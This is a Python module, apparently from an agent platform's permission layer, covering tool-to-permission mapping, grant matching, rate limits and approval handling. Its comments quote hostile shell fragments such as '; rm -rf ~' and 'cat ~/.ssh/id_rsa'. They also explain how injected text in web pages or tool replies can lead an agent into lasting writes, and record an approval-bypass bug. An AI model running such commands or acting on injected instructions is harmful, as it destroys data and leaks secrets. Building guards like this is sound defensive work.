        return "browser.read", f"site:{(s[4:] if s.startswith('www.') else s) or '*'}"
    if name.startswith("browser_"):
        return "browser.read", "site:*"
    # A shared terminal session: typing into it is its own action, grantable per session
    # (and refusable), apart from the agent's own run_command
    if name == "terminal_send":
        return "terminal.write", f"terminal:{args.get('session') or 'new'}"
    if name in ("terminal_read", "terminal_sessions"):
        return "terminal.read", f"terminal:{args.get('session') or '*'}"
    # A native app in a window: opening one starts software, acting in one is a person's
    # pointer and keys in it; each its own action so either can be granted or refused
    if name == "app_window_open":
        return "app.launch", f"nativeapp:{args.get('app') or '*'}"
    if name == "app_window_act":
        return "appwindow.act", f"appwindow:{args.get('window') or '*'}"
    if name in ("app_windows", "app_window_look"):
        return "appwindow.read", f"appwindow:{args.get('window') or '*'}"
    if name == "community_recall" or (name == "remember" and args.get("community")):
        # the community's notes are their own resource: "may share with my community"
        # is grantable, and deniable, apart from this machine's own memory
        return ("memory.read" if name == "community_recall" else "memory.write"), "memory:community"
    if name == "pool_task":
        return "pool.task", f"pool:{str(args.get('machine') or '').strip() or '*'}"
    # Training a small model (slm.py): its own action for the calls that spend something, a
    # teacher's model calls or this machine's hours, so "may read my datasets" and "may
    # start a training" are grantable apart. Reading stays plain tool.use.
    if name == "train_autopilot" or (name == "train_job" and args.get("action") == "start") or \
            (name == "train_datasets" and args.get("action") in ("write", "answer")):
        what = "run" if name == "train_autopilot" else "job" if name == "train_job" else "teach"
        return "model.train", f"train:{what}"
    if name in _MEM:
        action = _MEM[name][0]
        # Space-qualified so a grant can say "this subagent may write memory in the
        # marketing space and nowhere else" — the whole reason spaces are modelled
        # at the policy layer and not only in the UI.
        space = args.get("space_id") or args.get("space") or ""
        suffix = f"@{space}" if space else ""
        if action.startswith("memory"):
            return action, f"memory:{args.get('scope', 'user')}{suffix}"
        return action, f"kg:{space or '*'}"
    if name in _MEDIA:
        action, res = _MEDIA[name]
        if not res:
            res = f"media:{args.get('asset_id') or args.get('kind') or '*'}"
        return action, res
    if name in TOOL_ACTIONS:
        action, res = TOOL_ACTIONS[name]
        if name == "mail_send":
            res = f"mail:{args.get('to', '') or '*'}"
        elif name in ("mail_search", "mail_read") and args.get("folder"):
            res = f"mail:{str(args.get('folder')).lower()}"
        return action, res
    # A character is its own capability: "may restyle the crew" should be grantable, and
    # refusable, apart from every other tool — a cosmetic change is still a change.
    if name == "set_avatar":
        return "avatar.write", f"avatar:{args.get('who') or '*'}"
    # The office playground's look: its own action for the same reason — "may redecorate
    # my office" is grantable, and refusable, apart from every tool that does real work.
    if name == "set_office":
        return "office.write", "office:*"
    # a machine's own screen: grantable apart from everything else, per machine
    if name == "screen_face":
        return "face.write", f"screen:{args.get('machine') or 'here'}"
    # a Zero's hardware, per item: "may read the freezer's thermometer" and "may switch pin 17"
    # are grants of their own, for one agent or one app (devio.py)
    if name in ("device_get", "device_set"):
        from .devio import resource as _dev
        return ("device.get" if name == "device_get" else "device.set"), _dev(args.get("machine"), args.get("item"))
    if name in _SPACE:
        action, res = _SPACE[name]
        if not res:
            res = f"space:{args.get('name') or args.get('space_id') or '*'}"
        return action, res
    if name == "use_skill":
        return "skill.use", f"skill:{args.get('name', '') or '*'}"
    if name == "create_theme_shell":
        return "theme.shell", f"theme:{str(args.get('name') or '').strip() or '*'}"
    if name == "install_skill":
        return "skill.install", f"skill:{str(args.get('source') or '').strip() or '*'}"
    if name == "registry_publish":
        return "registry.publish", "registry:publish"
    if name == "registry_install":
        return "registry.install", "registry:install"
    # An ability for somebody: its own action, so apps, peers and linked teams are refused
    # it outright (_NO_CAPABILITY) and a person decides every one (ALWAYS_ASK).
    # Which company the desk is in, and a new one: their own actions, so nobody but the
    # person's own agent can ask (_NO_COMPANY) and a person decides each (ALWAYS_ASK).
    if name == "open_company":
        return "company.switch", f"company:{str(args.get('company') or '').strip().lower() or '*'}"
    if name == "new_company":
        return "company.create", f"company:{str(args.get('name') or '').strip().lower() or '*'}"
    if name == "add_to_company":
        return "company.people", (f"company:{str(args.get('department') or '').strip().lower() or '*'}"
                                  f"/{str(args.get('name') or '').strip().lower() or '*'}")
    if name == "request_capability":
        return "capability.grant", f"ability:{args.get('ability') or '*'}:{args.get('who') or 'self'}"
    # Writing a flow is its own capability, not another tool.use string: a flow definition
    # IS a set of standing permissions, so "may define a flow" and "may fetch a URL" are not
    # the same kind of question and must be grantable apart.
    # Enabling is its own: "may draft a flow" must never cover switching it on, which is the
    # moment its declared permissions become real (Remember on a "stays disabled" card did).
    if name in ("goal_save", "goal_update"):
        return "goal.write", "goal:" + (" ".join(str(args.get("goal") or args.get("title") or "*").split()).lower()[:80] or "*")
    if name == "goal_status":
        return "goal.read", "goal:*"
    if name == "create_flow":
        return "flow.write", f"flow:{args.get('name', '') or '*'}"
    if name == "enable_flow":
        return "flow.enable", f"flow:{args.get('name', '') or '*'}"
    # Building an agent is not "using a tool". It writes a standing definition that
    # says which model, tools and skills that agent will hold, so it is grantable
    # (and deniable) apart from everything else — see _NO_AGENT_WRITE.
    if name == "create_subagent":
        return "agent.write", f"agent:subagent/{args.get('name', '') or '*'}"
    # Re-pointing an agent at another model changes who is billed for its work, so it
    # is the same capability as defining one — never a tool.use string.
    if name == "set_agent_brain":
        return "agent.write", f"agent:subagent/{args.get('agent', '') or '*'}"
    # A huddle starts several agents talking, each a run on its own model: its own
    # action, so "may delegate to the researcher" does not quietly become "may convene
    # the whole team", and the resource names exactly who is in the room.
    # One specialist asking another mid-task. Its own action so the matrix of who
    # may message whom is a set of grants: principal = the asker, resource = the one
    # asked. "May delegate" and "may message" stay apart — a message is a question to
    # a peer, never a way to start work under somebody else's name.
    if name == "ask_agent":
        return "agent.message", f"agent:subagent/{str(args.get('agent', '')).strip().lstrip('@') or '*'}"
    if name == "huddle":
        who = sorted({str(a).strip().lstrip("@").lower() for a in (args.get("agents") or [])
                      if str(a).strip()})
        return "agent.huddle", f"agent:huddle/{','.join(who) or '*'}"
    if name == "list_flows":
        return "flow.read", "flow:*"
    # The rest of the parts (parts.py), each under the action its own family already had.
    if name == "mission_status":
        return "flow.read", f"flow:{args.get('mission') or '*'}"
    if name in ("work_on_goal", "mission_tell"):       # a mission of the person's, theirs and their own agent's
        return "flow.write", "flow:" + (" ".join(str(args.get("mission") or args.get("title") or "*").split()).lower()[:60] or "*")
    if name == "schedule_list":
        return "flow.read", "schedule:*"
    if name == "schedule_change":
        return "schedule.write", f"schedule:{args.get('schedule') or '*'}"
    if name == "project_create":
        return "project.create", "project:" + (" ".join(str(args.get("title") or args.get("name") or "*").split()).lower()[:60] or "*")
    if name == "project_edit":
        return "project.write", f"project:{str(args.get('project') or '').strip().lower() or '*'}"
    if name == "company_status":
        return "company.read", "company:*"
    if name == "company_edit":
        return "company.write", f"company:{str(args.get('company') or '').strip().lower() or '*'}"
    if name == "agent_list":
        return "agent.read", "agent:*"
    if name == "agent_edit":
        return "agent.write", f"agent:subagent/{str(args.get('agent') or '').strip().lstrip('@') or '*'}"
    if name == "app_list":
        return "app.read", "app:*"
    # OpenClaw plugins. Three actions, not one, because the three decisions are
    # genuinely different sizes: reading the catalogue costs nothing, installing
    # puts code on the disk (disabled), and enabling is the moment it can act.
    if name == "install_openclaw_plugin":
        return "plugin.install", f"ocplugin:{args.get('spec', '') or '*'}"
    if name == "enable_openclaw_plugin":
        return "plugin.enable", f"ocplugin:{args.get('id', '') or '*'}"
    if name in ("list_openclaw_plugins", "port_openclaw_plugin", "verify_openclaw_port",
                "openclaw_report"):
        # All three only READ: the brief and the check write nothing, and the
        # building they lead to happens through create_flow / add_mcp_server /
        # save_skill, each already gated on its own terms. Giving the brief its own
        # write-shaped action would be a permission for something that does not
        # happen here.
        return "plugin.read", f"ocplugin:{args.get('id', '') or '*'}"
    # Machine verbs get their own actions rather than another `tool.use` string.
    # "May update my machine" and "may read a file" have to be grantable apart, or
    # a grant written for one silently carries the other — which is the whole
    # reason this vocabulary exists rather than a single tool name match.
    if name == "update_agentos":
        return "system.update", "system:agentos"
    if name == "power_action":
        # per action: allowing the screen to lock must never cover a reboot
        return "system.power", f"power:{args.get('action', '') or '*'}"
    if name == "set_engine":
        return "system.engine", f"engine:{args.get('engine', '') or '*'}"
    if name == "share_folder":
        return "folder.share", f"fs:{args.get('path', '') or '*'}"
    if name == "list_folders":
        return "folder.read", "fs:*"
    if name == "tidy_folder":
        # looking reads names; sorting writes anywhere inside it. The place is worked out by the loop (`_place`)
        at = str(args.get("_place") or args.get("folder") or "") or "*"
        return ("fs.write", f"fs:{at}/*" if at != "*" else "fs:*") if args.get("into") or args.get("undo") else ("fs.read", f"fs:{at}")
    if name == "past_chats":
        return "chat.read", "chat:*"
    if name == "run_flow":
        return "agent.invoke", f"agent:flow/{args.get('flow', '') or '*'}"
    if name == "department_task":
        # the desk the agent loop resolved (`_desk`, never the model's), so a grant or a
        # deny on the desk's flow decides a department's task the way it decides run_flow
        return "agent.invoke", f"agent:flow/{args.get('_desk', '') or '*'}"
    if name == "delegate":
        sub = str(args.get("subagent", "") or "").strip().lstrip("@")
        if "@" in sub and args.get("_cross"):
            # the lead handing work to ANOTHER team crosses a link: the matrix decides it,
            # asked the first time and remembered as a cell, as a specialist's ask_agent is.
            # `_cross` is the agent loop's (never inside a mission, whose consent block
            # already granted agent.invoke on its linked roster member).
            return "agent.message", f"agent:subagent/{sub}"
        return "agent.invoke", f"agent:subagent/{sub or '*'}"
    # default: same "<tool> <command-or-args>" string the legacy Policies app matches,
    # so patterns like "tool:run_command git *" work the way users already expect
    desc = args.get("command", "") if name == "run_command" else json.dumps(args)
    return "tool.use", f"tool:{name} {desc}".strip()


# How long "remember" lasts, as the approval card and Telegram offer it. "chat" is the
# conversation the question came from (and a day at most); "hour" is sixty minutes;
# "always" is until somebody revokes it in Permissions. One function writes all three,
# for every surface, so a tap on the phone and a click at the desk mean the same thing.
REMEMBER_SCOPES = ("chat", "hour", "always")


def remember_scope(value) -> str:
    """The card's answer as a scope: True (older pages) is 'always', a known word is
    itself, anything else is no remember at all."""
    if value is True:
        return "always"
    v = str(value or "").strip().lower()
    return v if v in REMEMBER_SCOPES else ""


def write_remembered(store, offer: dict, scope: str, via: str = "an approval") -> str:
    """Write the grant an approval offered, for as long as the person chose."""
    scope = remember_scope(scope) or "always"
    if offer.get("sealed"):
        scope = "chat"               # Auto in the sandbox is this chat's, whatever button sent it
    if offer.get("script"):
        scope = "always"             # until the script changes: the grant names these bytes (scripts.py)
    if offer.get("mission"):
        from . import pursuitfree    # one yes for this mission, until it ends or is taken back there
        pursuitfree.on(store, str(offer["flow"]), bool(offer.get("open")), via)
        return next((g["id"] for g in pursuitfree.rows(store, str(offer["flow"]))), "")
    conv = str(offer.get("conversation_id") or "")
    if scope == "chat" and not conv:
        scope = "hour"               # nothing to scope to (an app, a schedule): an hour
    expires = {"hour": time.time() + 3600, "chat": time.time() + 86400}.get(scope)
    words = {"chat": "for this chat", "hour": "for an hour", "always": "until revoked"}[scope]
    return store.add_grant(offer["principal_kind"], offer["principal_id"], offer["action"],
                           offer["resource"], source="user",
                           note=(offer.get("note") or f"allowed {words} from {via}")[:300],
                           expires_at=expires,
                           # "card": a yes remembered from an approval card, so Permissions →
                           # Approvals can list every one (a hand-written rule has none)
                           source_ref=f"conv:{conv}" if scope == "chat" else "card")


def _match(pattern: str, value: str) -> bool:
    return fnmatch.fnmatchcase(value, pattern or "*")


def command_covered(pattern: str, command: str, match=None) -> bool:
    """Does a pattern written for one command (`git *`, `npm test*`) cover this command
    line? Each command in a chain must match on its own, and a line that redirects,
    substitutes or backgrounds anything is never covered by a wildcard. A glob's `*`
    also matches `; rm -rf ~`, so `git log; bash -c …` read as covered by `git *`."""
    from .tools import BACKGROUND, CONNECTORS, DANGEROUS_META
    match = match or (lambda p, v: fnmatch.fnmatchcase(v, p))
    cmd = (command or "").strip()
    if not _has_glob(pattern or "") or pattern.strip() == "*":
        return match(pattern or "*", cmd)
    if DANGEROUS_META.search(cmd) or BACKGROUND.search(cmd):
        return False
    # `{cd*,npm*}`: the programs one remembered chain used, each command matching one
    # of them ("Always" on `cd app && npm test` has to cover the next such chain)
    pat = pattern.strip()
    alts = [a.strip() for a in pat[1:-1].split(",") if a.strip()] \
        if pat.startswith("{") and pat.endswith("}") else [pattern]
    segs = [x.strip() for x in CONNECTORS.split(cmd) if x.strip()]
    return bool(segs) and all(any(match(a, x) for a in alts) for x in segs)


def resource_match(pattern: str, resource: str) -> bool:
    """A grant's resource pattern against a call's resource. Shell commands are matched
    one command at a time (command_covered); everything else is a plain glob."""
    pat = pattern or "*"
    pre = "tool:run_command "
    if resource.startswith(pre) and pat.startswith("tool:run_command") and pat != "tool:run_command*":
        body = pat[len("tool:run_command"):].lstrip()
        return command_covered(body, resource[len(pre):])
    return _match(pat, resource)


# The IO gates: every capability call arrives via one of these surfaces. Grants may be
# scoped to a subset (grants.surfaces csv); '*' means all surfaces (the default).
# `webhook` is another service calling in over HTTP to start a flow — a gate with no
# human behind it at all, which is exactly why it is nameable in a grant.
SURFACES = ("gui", "tui", "telegram", "whatsapp", "api", "task", "webhook")


# How much a channel is trusted, independent of who is asking. This is a property
# of the WAY IN, not of the principal: the same person is more exposed over
# WhatsApp than sitting at the machine, and a channel with nobody watching cannot
# answer an approval prompt at all.
POSTURES = ("inherit", "read_only", "ask", "full")


# Where the content in this turn came from. The grants system answers "who is
# asking"; this answers "on whose say-so" — and they are different questions.
# A web page, an MCP server's reply or a document the agent was handed can all
# contain text shaped like an instruction, and the model has no reliable way to
# tell that apart from the user's own words. So the rule is not "detect the
# attack" (undecidable) but "a risky action whose turn has swallowed untrusted
# content is not something a machine gets to decide alone".
#
#   off    — no escalation (the old behaviour; explicit, not accidental)
#   ask    — a risky action after untrusted content asks, even at full autonomy
#   strict — it is refused outright
TAINT_MODES = ("off", "ask", "strict")

# Tools that are safe to run but WRITE something an agent reads back later: a memory, a
# fact in the graph, a skill other agents load, an automation that runs on a hot corner.
# After untrusted content these are held for a person like a risky step, because a web
# page that can get one line into memory or a skill is a page that speaks in every later
# turn. Reading stays free; only the write that outlives the turn is shown.
TAINT_WATCH = {"mission_tell", "goal_save", "goal_update", "project_edit", "company_edit", "schedule_change", "remember", "remember_way", "forget", "kg_add", "save_skill", "save_automation",
               # steps kept to be replayed later, and steps replayed now: never on a page's say-so
               "save_recording", "replay_recording", "flow_add_step", "flow_add_browser_steps",
               # a routine replays steps as if you had started it: never on a page's say-so
               "run_automation",
               # history a person trusts later, and a page's words are not theirs to commit
               "git_init", "git_commit", "git_branch"}

# Paranoid is "ask before anything that isn't just reading". Before 0.6.18 it behaved
# exactly like balanced, under a label that said "asks before every action".
PARANOID_FREE = {
    "browser_open", "browser_read", "browser_scroll", "browser_screenshot", "browser_tabs",
    "browser_wait_for_person", "browser_sign_in", "browser_sites",
    "list_scripts", "list_recordings", "mission_xray", "terminal_sessions", "terminal_read",
    "app_windows", "app_window_look",
    "read_file", "list_dir", "search_files", "list_folders", "read_source", "search_docs",
    "fetch_url", "recall", "kg_query", "timeline", "list_spaces", "list_flows", "list_assets",
    "get_asset", "list_automations", "read_app_data", "system_info", "desktop_state",
    "list_windows", "list_themes", "list_notifications", "git_status", "git_log", "git_diff",
    "mail_search", "mail_read", "calendar_events", "find_tools", "find_services", "use_skill",
    "discover_mcp_servers", "list_openclaw_plugins", "openclaw_report",
    # talking to the person, and a mission's own bookkeeping: nothing outside changes
    "notify", "brief_item", "finish", "note", "read_handle", "show_scene", "show_big", "scene_ask", "scene_try", "scene_done", "work_plan", "goal_status",
    # the parts read back (parts.py)
    "project_list", "project_status", "company_status", "mission_status", "schedule_list", "agent_list", "app_list", "past_chats",
    # reading a mission's own tables, in its own file (writing them is asked for in paranoid mode)
    "mission_db_query",
}

# What an app may do without a grant. An app is somebody's JavaScript, often a stranger's
# from the shared catalogue, so its free reach is the web and a few harmless tools.
# Files, memory, mail, the shell and every other tool ask the first time (the offer
# remembers it) or come from the manifest the person approved. The old default let any
# SAFE call through, and the shell's "safe" commands include `cat ~/.ssh/id_rsa`.
APP_FREE_ACTIONS = {"net.fetch", "media.read", "flow.read", "space.read"}
APP_FREE_TOOLS = {"system_info", "notify", "search_docs", "list_themes", "desktop_state"}


# How fast a principal may spend what it has been granted.
#
# Grants answer "may it?" and budgets answer "how long?" — neither answers "how often?".
# A subagent is bounded by max_steps and a flow by its delegation budget, but a user app
# runs in a browser tab and can loop for as long as the tab is open. A grant of fetch_url
# is consent to fetch pages, not consent to fetch six hundred a minute, and the difference
# between those two is the only thing standing between a bug in a refresh handler and a
# machine hammering somebody else's API all night.
#
# Two thresholds, because the two failures look different, and a real runaway can wear
# either shape. A tight loop is a BURST — many calls in a few seconds; the burst ceiling
# catches it at once. A patient loop is a DRIP — a rate low enough to stay under the burst
# ceiling forever (fetch a page every half-second, all night) while still hammering
# somebody else's API; the SUSTAINED ceiling, a lower rate over a much longer window,
# is the only thing that sees it. Neither subsumes the other: a legitimate dashboard
# bursts on refresh but does not sustain, so it must pass the first and the second.
# Calls are metered in CLASSES, because "too many" means different numbers for different
# things. Six model calls a minute from a dashboard is money leaving at a rate nobody asked
# for; six fetches is a page refreshing. Counting them together would either quarantine
# every working app or catch no runaway at all.
LLM_TOOLS = {"llm_generate", "generate_image", "generate_video", "appLLM.stream", "app→appLLM.stream",
             "generate_wallpaper", "create_theme", "create_app",
             "pool_llm"}          # a community member thinking with this machine's brain


def call_class(tool: str) -> str:
    t = (tool or "").split("→")[-1]
    if t in LLM_TOOLS:
        return "llm"
    return "tool"


# principal kind -> class -> (calls allowed, window seconds), the BURST ceiling.
# Grounded in what this machine actually does: its busiest legitimate app burst was 25
# fetches in 10s on refresh, and no app has ever made more than a handful of model calls in
# a minute. So the tool limit sits above real bursts and the llm limit sits just above real
# use — a runaway loop passes both by an order of magnitude.
RATE_DEFAULTS = {
    "app":      {"llm": (6, 60), "tool": (60, 20)},
    # a linked team's agent: questions, not work — a handful a minute is a conversation
    "team":     {"llm": (6, 60), "tool": (20, 60)},
    # a member thinking with the leader's brain: one turn is several model calls, and a
    # small machine running a mission makes a few turns a minute at most
    "pool":     {"llm": (40, 60), "tool": (20, 60)},
    "subagent": {"llm": (20, 60), "tool": (120, 20)},
    "flow":     {"llm": (20, 60), "tool": (120, 20)},
}

# The SUSTAINED ceiling: a lower rate over a much longer window, to catch a drip that
# never bursts. The windows are ~15x the burst windows and the budgets are set so a
# legitimate app that bursts on refresh but then goes quiet stays well under, while a
# steady loop — even one paced to slip under the burst limit — crosses it. tool: 300 in
# 5 min is one call every second, sustained; a real refresh every 30s is nowhere near it.
# llm: 30 model calls in 10 min is far above any real app and far below a spend runaway.
SUSTAIN_DEFAULTS = {
    "app":      {"llm": (30, 600), "tool": (300, 300)},
    "team":     {"llm": (30, 600), "tool": (60, 600)},
    "pool":     {"llm": (240, 600), "tool": (60, 600)},
    "subagent": {"llm": (60, 600), "tool": (600, 300)},
    "flow":     {"llm": (60, 600), "tool": (600, 300)},
}

# Who can be STEERED rather than held outright the first time it crosses a ceiling.
# The rung only exists because there is something at the other end that reads a refusal
# and can change its mind: a flow master and a subagent are models in a loop, and the
# refusal text reaches them as the tool's result. An app is a browser tab running
# somebody's JavaScript — a loop there does not read English and will not correct, so an
# app is still held on the first trip. This is why the ladder is two rungs and not three:
# a middle "read-only" rung would need a notion of a constrained principal that this OS
# does not have, and inventing one to round the ladder out would be worse than saying so.
STEER_KINDS = ("flow", "subagent")
# How long a steer stays on the record. A SECOND trip inside this window is the loop
# ignoring the correction, and that is held. Ten minutes is long enough that a burst and
# a genuine runaway are not confused, and short enough that a mission steered this morning
# is not held this evening for a fresh, unrelated burst.
STEER_WINDOW = 600.0


def rate_limits(cfg: dict, kind: str) -> dict | None:
    conf = (cfg.get("security") or {}).get("rate_limits")
    if conf is not None and not conf:
        return None                       # explicitly disabled
    table = {**RATE_DEFAULTS, **(conf or {})}
    lim = table.get(kind)
    return {k: tuple(v) for k, v in lim.items()} if lim else None


def sustain_limits(cfg: dict, kind: str) -> dict | None:
    """The sustained ceiling, disabled together with the burst one (they are one
    feature) and overridable via security.sustain_limits in the same shape."""
    if rate_limits(cfg, kind) is None:
        return None
    conf = (cfg.get("security") or {}).get("sustain_limits")
    table = {**SUSTAIN_DEFAULTS, **(conf or {})}
    lim = table.get(kind)
    return {k: tuple(v) for k, v in lim.items()} if lim else None


# One permission asked for or refused again and again is held on its own (docs/design/blocks.md,
# Quarantine). Asked for as "if a lot of any permission gate has been called or scrutinized, that
# permission has to be quarantined as well". The rest of the block keeps working; the person is
# told once instead of being asked each time, and releases it in Permissions → Quarantine.
PERM_HOLD_N, PERM_HOLD_S = 10, 600           # this many asks or refusals of one permission in this long
PERM_KIND = "permission"                      # the quarantine row's principal_kind
# Rules that are already a stop of their own, or a question nothing can remember: never counted.
_PERM_SKIP = ("quarantined", "steered", "paused", "integrity-hold", "ethics", "audit-unavailable",
              "rate", "hard-line", "protected")


#: What the agent that was refused hears. The person gets it as a question where a yes can help (holds.py), so nobody is sent to a settings page.
HELD_WORDS = ("Don't try it again: every try is refused until the person lets it go. On a goal, and under your answer in a chat, they get a button for that. "
              "Do what you can without it, and say in your answer what you couldn't do without it.")


def perm_key(principal, action: str, resource: str) -> str:
    """The one permission a decision is about: who, what, and on what thing. A tool's resource
    carries its arguments ("tool:run_python {…}"), so only the tool's name is kept: asking for
    the same tool with other words is asking for the same permission again."""
    res = resource or ""
    if res.startswith("tool:"):
        res = res.split(" ", 1)[0]
    return f"{principal.kind}:{principal.id}|{action}|{res[:200]}"


def perm_words(key: str) -> str:
    """A held permission in words, for the card and the list."""
    who, _, rest = key.partition("|")
    action, _, res = rest.partition("|")
    kind, _, pid = who.partition(":")
    name = "your agent" if kind == "user" else (pid or kind)
    return f"{name}: {action} on {res.split(':', 1)[-1] or res}"


class RateMeter:
    """In-memory call history per principal. Never touches the database: this is consulted
    on every single capability call, and a gate that costs a write is a gate somebody will
    eventually be tempted to remove."""

    def __init__(self):
        self._calls: dict = {}   # label -> [timestamps], trimmed to the widest window asked of it

    def record(self, label: str, now: float, keep: float):
        # Principals come and go — an app installed and removed, a flow renamed,
        # a subagent used once — and each left an entry here forever. They are
        # small, but "forever" on a machine that runs for months is the shape of
        # every leak in this file's neighbourhood.
        if len(self._calls) > 512:
            for dead in [k for k, v in self._calls.items() if not v][:256]:
                del self._calls[dead]
        q = self._calls.setdefault(label, [])
        q.append(now)
        if len(q) > 4096:                 # bounded: a runaway must not also eat memory.
            del q[:-4096]                 # wide enough that the sustained window is never
        cut = now - keep                  # under-counted by the cap at any real rate.
        while q and q[0] < cut:
            q.pop(0)

    def count(self, label: str, now: float, window: float) -> int:
        cut = now - window
        return sum(1 for t in self._calls.get(label, ()) if t >= cut)

    def forget(self, label: str):
        self._calls.pop(label, None)


# A decision that must reach a PERSON — the taint ceiling ("this step is being shown to
# you rather than assumed") and the actions confirmed every time, full autonomy included.
# Autonomy is trust in YOUR instructions; neither rule is about that. So the agent loop
# sets this around the approver call, and every approver that answers on autonomy when
# nobody is watching (a headless run, a schedule, a linked team's question) or answers
# for a person who IS reachable (Telegram, WhatsApp) checks it first: nobody there means
# no, and somebody there means ask them. Found by driving a linked team's question into a
# file write on a machine at full autonomy — the ask was answered by nobody, yes.
import contextvars as _cv
_NEEDS_PERSON: "_cv.ContextVar[str]" = _cv.ContextVar("needs_person", default="")


def needs_person() -> str:
    """Why the decision being approved right now must be a person's ('' when it need not)."""
    return _NEEDS_PERSON.get()


# What the agent said in the reply that made the call being approved, set by the agent
# loop around the approver like `_NEEDS_PERSON`. Every approver (the desktop's card,
# Telegram, WhatsApp) reads it through `approvalcard.card` to say what the step is FOR,
# without a fifth argument on every approver signature in the OS.
_SAID: "_cv.ContextVar[str]" = _cv.ContextVar("approval_said", default="")


def said() -> str:
    """The agent's words before the call being approved ('' when it said none)."""
    return _SAID.get()


# Which step card the approval is for. Chat drew "awaiting approval" on a step with no way to
# reach its card; with the id, tapping the step brings the card up.
_CALL: "_cv.ContextVar[str]" = _cv.ContextVar("approval_call", default="")


def call_id() -> str:
    return _CALL.get()


# How the approval being waited on ended. The agent loop puts an empty dict here around the
# approver; whichever card settles it first writes into it (server.request_approval's desk,
# Telegram, WhatsApp), and every other card and the agent read it. Reported as "it said
# approved on another screen, but that wasn't me": a card nobody answered timed out on the
# desktop first, and every other card read that as answered elsewhere, while the agent was
# told its own autonomy had refused it.
_ASKED: "_cv.ContextVar[dict | None]" = _cv.ContextVar("approval_outcome", default=None)

# how: "answered" (a person tapped yes or no; `via` says where, `approved` which),
# "timeout" (nobody answered within `minutes`), "nobody" (no screen open, no phone paired), "stopped" (the person pressed Stop),
# "allin" (a goal the person went all in on: nothing is asked, pursuitallin.py)
OUTCOMES = ("answered", "timeout", "stopped", "nobody", "allin")


def note_outcome(how: str, **detail) -> None:
    """Record how the approval being waited on ended. The first one counts."""
    d = _ASKED.get()
    if d is not None and not d.get("how") and how in OUTCOMES:
        d.update(how=how, **detail)


def approval_outcome() -> dict:
    """How the approval being waited on ended so far ({} when nothing said)."""
    return dict(_ASKED.get() or {})


def closed_words(outcome: dict) -> str:
    """The line a phone's card is closed with, read from how the approval ended."""
    how = outcome.get("how")
    if how == "answered":
        verb = "Allowed" if outcome.get("approved") else "Denied"
        return f"→ {verb} {outcome.get('via') or 'somewhere else'}."
    if how == "timeout":
        mins = outcome.get("minutes")
        within = f" within {mins} min" if mins else ""
        tail = " It's on your Brief." if outcome.get("brief") else ""
        return f"⌛ Nobody answered{within}, so this wasn't done.{tail}"
    if how == "stopped":
        return "→ Stopped, so this wasn't done."
    return "→ This step was called off before anyone answered, so it wasn't done."


# ---- standing permissions for a linked team ----------------------------------------------
#
# A question from another team taints the run that answers it, so every step that would
# change something needs a person — and nobody is at a network call to say yes. That is
# the right default and the wrong ceiling for work you WANT another team to hand you: a
# scheduled mission on their machine asking your analyst to write this week's report
# into a shared folder. A standing permission is that one decision made ahead of time,
# by the person here, narrowly:
#
#   principal team:<link>/*   action team.act   resource "<agent>|<action>|<scope>"
#
# an ordinary grants row (Permissions lists and revokes it; ending the link revokes it;
# every change is an audit row). It lifts the taint ceiling for exactly that agent doing
# exactly that action inside that scope — and only when EVERY untrusted thing in the run
# came from that same link (a page the analyst also fetched is not covered). It never
# reaches past the ceiling: hard blocks, built-in denies, the channel and rate ceilings
# and any explicit deny row still apply; `strict` taint still refuses; and the actions
# confirmed every time (ALWAYS_ASK) and self-modification can never be made standing.
STANDING_ACTIONS = ("fs.write", "memory.write", "kg.write", "media.generate", "media.write",
                    "tool.use")
# tool.use is an ALLOW-list, not a deny-list: "tool.use" also names a shell
# (run_command, run_python), git pushes, messages sent out and the desktop's own
# controls, and a deny-list is correct only until the next tool is added. These two
# make something here and change nothing else.
STANDING_TOOLS = ("save_report", "notify")
# Only on a row provisioning wrote for a Zero this machine set up (zero.zero_standing): asked for
# at its own screen, a schedule runs later exactly as that Zero's chat runs (scheduler.zero_job),
# so allowing it gives nobody more than the chat. Never on a row a person or another link wrote.
PROVISION_TOOLS = ("schedule_task",)
_NO_STANDING_DIRS = {"/", "/home", "/Users", "/root", "/etc", "/usr", "/bin", "/sbin", "/lib",
                     "/lib64", "/boot", "/var", "/opt", "/srv", "/tmp", "/dev", "/proc", "/sys",
                     "/System", "/Library", "/Applications", "/private", "/private/tmp"}


def standing_resource(agent: str, action: str, scope: str) -> str:
    return f"{agent}|{action}|{scope}"


def standing_refusal(action: str, scope: str, source: str = "") -> str:
    """Why this could never be a standing permission ('' when it could). `source` is the row's:
    a provision row may also cover PROVISION_TOOLS."""
    if action not in STANDING_ACTIONS:
        return (f"'{action}' cannot be allowed ahead of time for another team — only "
                f"{', '.join(STANDING_ACTIONS)}")
    sc = (scope or "").strip()
    if not sc or sc in ("*", "fs:*", "fs:/*", "tool:*", "memory:*", "kg:*", "media:*"):
        return "say exactly what it covers — a folder, a tool — never everything"
    if action == "fs.write":
        if not sc.startswith("fs:/"):
            return "a folder is given as a full path (~/shared or /srv/reports)"
        folder = sc[3:].rstrip("*").rstrip("/") or "/"
        top = folder.strip("/").split("/")
        if folder in _NO_STANDING_DIRS or folder == os.path.expanduser("~").rstrip("/") or \
                (top[0] in ("home", "Users") and len(top) <= 2) or \
                any(part.startswith(".") for part in folder.split("/")):
            return (f"'{folder}' is too wide to hand another team — name a folder inside it "
                    f"(~/shared, ~/reports), never your home, a system folder or a hidden one")
    if action == "tool.use":
        name = sc[5:].split(" ", 1)[0].rstrip("*") if sc.startswith("tool:") else ""
        if name not in STANDING_TOOLS and not (source == "provision" and name in PROVISION_TOOLS):
            return (f"'{name or sc}' cannot be allowed ahead of time for another team — of the "
                    f"tools, only {', '.join(STANDING_TOOLS)}: the rest reach a shell, send "
                    f"something out or change this OS, and each of those is a person's yes")
    return ""


def _fs_real(resource: str, workspace: str = "") -> str:
    """`fs:<path>` as the write will actually land: `~` expanded, a relative path taken
    from the workspace (tools._abs), `..` and symlinks resolved. A glob is not a path —
    `fs:/shared/*` also matches `fs:/shared/../../home/me/.bashrc` — so a standing
    permission is matched against THIS, never against the text a model wrote."""
    raw = resource[3:] if resource.startswith("fs:") else resource
    p = os.path.expanduser(raw or "")
    if not os.path.isabs(p):
        p = os.path.join(os.path.expanduser(workspace or "~"), p)
    return "fs:" + os.path.realpath(p)


_FS_ACTIONS = ("fs.read", "fs.write", "folder.share")


def _fs_pattern(pattern: str, workspace: str = "") -> str:
    """A file grant in the same terms as the path it is matched against: `~` expanded, relative
    taken from the workspace, the folder part resolved. The part from the first wildcard on
    is left alone. A pattern that opens with a wildcard names no folder and stays as written."""
    if not pattern.startswith("fs:"):
        return pattern
    raw = pattern[3:]
